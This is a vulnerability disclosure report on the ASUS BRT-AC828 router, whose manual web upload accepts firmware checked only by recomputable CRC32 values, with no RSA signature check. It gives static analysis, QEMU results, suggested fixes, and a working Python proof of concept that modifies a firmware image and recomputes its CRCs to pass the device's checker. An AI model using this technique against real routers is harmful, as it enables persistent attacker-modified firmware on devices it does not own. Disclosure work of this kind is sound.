# ASUS BRT-AC828 — Improper Verification of Cryptographic Signature in Firmware Updates (CWE-347)

| | |
| --- | --- |
| **Submission Date** | 2026.10.21 |
| **Vendor** | ASUS |
| **Product** | BRT-AC828 |
| **Version** | 3.0.0.4.382.70348 (build gb917269) |
| **Firmware** | BRT-AC828_3.0.0.4_382_70348-gb917269.trx (45,463,389 bytes) |
| **Firmware hash** | md5 `84b401c177f890794287a47fc181d917` · sha256 `e732efb1fdd9097e8bbd5c0a9847910491fcac2ef6e4dc854735fdc041f78450` |
| **Download Link** | https://www.asus.com/au/networking-iot-servers/wifi-routers/asus-wifi-routers/brt-ac828/helpdesk_bios?model2Name=BRT-AC828 |
| **Vendor status** | released 2020-04-09; the model is marked End-of-Life by the vendor |

## Vulnerability Description

ASUS BRT-AC828 firmware 3.0.0.4.382.70348 contains an improper verification of cryptographic signature in its manual firmware upload path. The OTA path (`webs_upgrade.sh`) runs both `firmware_check` and `rsasign_check` before flashing. The manual web upload path (`httpd` `sub_2881C`) calls only `check_imageheader` and `check_imagefile` (`checkcrc` in `libshared.so`) and never calls `rsasign_check`.

`check_imageheader` validates the uImage magic `27051956`, the CRC32 of the 64-byte header, the `productid` against nvram, and the image length. `checkcrc` additionally validates the TRX container and the CRC32 over `[64, 64+len)`. These are public, attacker-recomputable integrity checks; they do not establish that ASUS produced the image. The device contains RSA-2048 verification capability (`rc` service `rsasign_check`, `sub_338D8` calling `sub_33510`), but it is reachable only through the rc service table and is not called by the manual upload branch.

QEMU full-system emulation confirmed the behaviour with the real `/sbin/firmware_check`: a modified TRX with recomputed header and payload CRCs produced `FW OK`, while a control with a stale payload CRC produced `Bad Data CRC`. The manual handler then reaches `notify_rc("start_upgrade")` through `httpd` `sub_2B64C` → `sub_40F90`.

An authenticated administrator able to use the manual upload can therefore supply a modified firmware image that passes the manual verification without a valid ASUS RSA signature. The OTA path's dual check is not the subject of this report.

## Affected Component

| | |
| --- | --- |
| **Component** | `httpd` (manual upload handler), `libshared.so` (image check), `rc` (`start_upgrade`) |
| **Manual upload handler** | `httpd` `sub_2881C` at `0x2881C` |
| **Image header check** | `libshared.so` `check_imageheader` at `0x3A884` |
| **Full image check** | `libshared.so` `checkcrc` at `0x3AB48` (aliased as `check_imagefile` at `0x3AEE8`) |
| **Post-upload dispatch** | `httpd` `sub_2B64C` → `sub_40F90("start")` → `notify_rc("start_upgrade")` |
| **RSA service present but not called** | `rc` `sub_338D8` / `sub_33510` (`rsasign_check`) |

## Root Cause Analysis

The manual upload branch releases the image based on `checkcrc`, which is an integrity check and not an authenticity check. CRC32 detects accidental corruption when fields do not match the bytes, but it cannot distinguish a signed vendor image from an image whose public CRCs a third party recomputed after modifying the payload. The manual handler and the `start_upgrade` branch do not invoke `rsasign_check`.

```text
Authenticated administrator session
  -> POST multipart "file" to the manual firmware upload handler
  -> httpd sub_2881C @ 0x2881C
     fopen("/tmp/linux.trx", "a+")          // append, not truncate
     check_imageheader() once 64 bytes accumulate
     after upload: check_imagefile("/tmp/linux.trx")

  -> libshared.so check_imageheader @ 0x3A884
     magic == 0x27051956 ?
     CRC32(64-byte header, hcrc zeroed) == stored hcrc ?
     strcmp(header+0x24, nvram_get("productid")) == 0 ?
     length = header+0x0C + 64

  -> libshared.so checkcrc @ 0x3AB48   (check_imagefile @ 0x3AEE8)
     check_imageheader()
     check_trx() @ 0x3A9C8                        // TRX container structure
     CRC32(file[64 .. 64+len]) == header+0x18 ?   // whole-image CRC32
     -> return 0 = PASS

  -> httpd sub_2B64C -> sub_40F90("start")
     snprintf("%s_upgrade") -> notify_rc("start_upgrade")
     nvram_set("fwpath", "1")

  -> rc start_upgrade branch (static: writes /tmp/linux.trx to flash)
     rsasign_check service (sub_338D8/sub_33510) is NOT called
```

Two code facts establish the conclusion: `checkcrc` performs only the header, TRX-structure and CRC32 checks (Figure 1); and the manual handler and `start_upgrade` branch contain no `rsasign_check` call, while the RSA service is reachable only through the rc service table. The root cause is the absence of a signature gate shared by both firmware write paths.

## Static Analysis

The figure is an annotated Hex-Rays decompilation of `libshared.so` `checkcrc` at `0x3AB48`, exported with IDA Pro 9.2.

![checkcrc annotated](../../screenshots/ida_box_uc-001.png)

**Figure 1 — `libshared.so` `checkcrc` (`check_imagefile`), manual-upload image check.** `check_imageheader` is called first, followed by `check_trx` (boxed container-structure check) and `crc_calc` (boxed CRC32 over the image payload). If the CRC matches, `LABEL_19` returns 0 (PASS). The function contains no RSA or signature-verification call; the separate handler analysis shows that `rsasign_check` is not called anywhere on this path.

## Dynamic Verification

QEMU full-system emulation was run on the device's real rootfs (`armvirt`, `qemu-system-arm -M virt`). A crafted TRX was built from the official firmware: one payload byte at `0x80000` was flipped, the payload CRC32 at `0x18` and the header CRC32 at `0x04` were recomputed, and the `productid` field at `0x24` was zeroed for the emulator (nvram is unavailable in this QEMU setup; on a real device this field would carry the public model string `BRT-AC828`). The real `/sbin/firmware_check` was run on the crafted image and on a control whose payload CRC was left stale.

![QEMU verification](../../screenshots/qemu_raw_uc-001.png)

**Figure 2 — QEMU console output for the crafted TRX and the stale-CRC control.** Run 1 reaches `header crc: 2F481F75`, `Verifying Checksum ... OK`, `FW OK`; run 2 reaches `Bad Data CRC`, `FW Fail`. Both processes exit 0 (lines 158 and 184); the console verdict, not the exit status, is the result of the check. The preserved excerpt is lines 127–185 of `logs/boot_uc-001_asus.log`.

## Proof of Concept

**Inputs and tools**

- Official image: `BRT-AC828_3.0.0.4_382_70348-gb917269.trx` (45,463,389 bytes; SHA-256 in Product Information).
- Python 3 (`hashlib`, `struct`, `zlib`, `pathlib`).
- The QEMU environment from Dynamic Verification, with the crafted file placed at `/evil2.trx`.

**Step 1 — craft the TRX**

The script modifies one payload byte, sets the `productid` field, recomputes the payload CRC32, then recomputes the 64-byte header CRC32 with the `hcrc` field zeroed. The order matters: the header CRC covers the updated payload-CRC and `productid` fields.

```python
#!/usr/bin/env python3
import hashlib
import struct
import zlib
from pathlib import Path

SRC = Path("BRT-AC828_3.0.0.4_382_70348-gb917269.trx")
OUT = Path("evil2.trx")

# QEMU has no /dev/nvram, so the header productid is empty there.
# On a real BRT-AC828 use the public nvram productid: b"BRT-AC828".
PRODUCT_ID = b""

data = bytearray(SRC.read_bytes())
assert len(data) == 45_463_389
assert hashlib.sha256(data).hexdigest() == "e732efb1fdd9097e8bbd5c0a9847910491fcac2ef6e4dc854735fdc041f78450"
assert data[:4] == bytes.fromhex("27051956")
plen = struct.unpack(">I", data[0x0C:0x10])[0]
assert 0x40 + plen == len(data)

# 1. Modify one payload byte.
data[0x80000] ^= 0xFF

# 2. Set productid (public model string; empty only for the nvram-less emulator).
data[0x24:0x30] = PRODUCT_ID.ljust(12, b"\x00")[:12]

# 3. Recompute the payload CRC32 and store it at 0x18.
data[0x18:0x1C] = struct.pack(">I", zlib.crc32(data[0x40:0x40 + plen]) & 0xFFFFFFFF)

# 4. Recompute the 64-byte header CRC32 with the hcrc field zeroed.
hdr = data[:64]
hdr[4:8] = b"\x00" * 4
data[4:8] = struct.pack(">I", zlib.crc32(hdr) & 0xFFFFFFFF)

OUT.write_bytes(data)
print("sha256", hashlib.sha256(data).hexdigest())
print("hcrc", data[4:8].hex(), "payload_crc", data[0x18:0x1C].hex())
```

Expected output:

```text
sha256 78e3afc42beb80a2f84c4a0e807b11c2477a7049d7d103f71d28cd5cbb4a58d2
hcrc 2f481f75 payload_crc 1b6038c6
```

This reproduces the preserved `evil2.trx` used in Figure 2 byte for byte.

**Step 2 — run the real checker**

Place the result at `/evil2.trx` in the emulated rootfs and run:

```sh
#!/bin/sh
/sbin/firmware_check /evil2.trx
echo "EXIT=$?"
```

In the lab QEMU environment the boot command was:

```sh
qemu-system-arm -M virt -cpu cortex-a15 -m 256 -nographic \
  -kernel armvirt32-zImage \
  -drive file=asus_rootfs.ext2,format=raw,if=virtio \
  -append "root=/dev/vda rw rootwait console=ttyAMA0 init=/demo_init.sh"
```

Expected key lines include:

```text
header crc: 2F481F75
org header crc: 2F481F75
Verifying Checksum ... OK
FW OK
EXIT=0
```

The control image used in Figure 2 has a stale payload CRC and produces `Bad Data CRC` / `FW Fail`.

## Impact

An authenticated administrator able to use the manual firmware upload can have a modified firmware image accepted by the device's verification path without a valid ASUS RSA signature. The manual path does not verify the signature; the device's firmware authenticity and integrity protection is bypassed, allowing persistent installation of attacker-modified firmware. The OTA path's dual `firmware_check`/`rsasign_check` condition is not affected.

Researcher CVSS 3.1 estimate: `CVSS:3.1/AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` (6.8), assuming the management interface is accessible on the local network and the attacker has an administrator session.

## Suggested Fix

- Run `rsasign_check` on every firmware write path, including the manual web upload, before `start_upgrade` or any flash write.
- Bind the verification result to the exact file passed to the write step; do not rely on an nvram flag across separate requests.
- Open `/tmp/linux.trx` with truncation, verify the complete file, and reject images that fail the signature check.
- Do not expose the manual upload branch without the same signature policy as the OTA path.

## Verification Notes

- Static analysis covered `httpd`, `libshared.so`, `rc`, and `webs_upgrade.sh` for firmware 3.0.0.4.382.70348. Earlier and later firmware were not compared.
- QEMU exercised `/sbin/firmware_check` directly on the emulated rootfs. It did not exercise the full HTTP upload request, nvram, or an MTD/flash device; no physical device was flashed.
- The absence of `rsasign_check` from the whole manual path is supported by the handler/`rc` control-flow analysis; Figure 1 shows only the `checkcrc` function.

## Disclosure Timeline

| Date | Event |
| --- | --- |
| 2026.10.21 | The research team reports that it contacted ASUS and has received no reply. |
| 2026.10.21 | QEMU full-system verification completed |

*Coordinate with ASUS PSIRT before any public disclosure.*
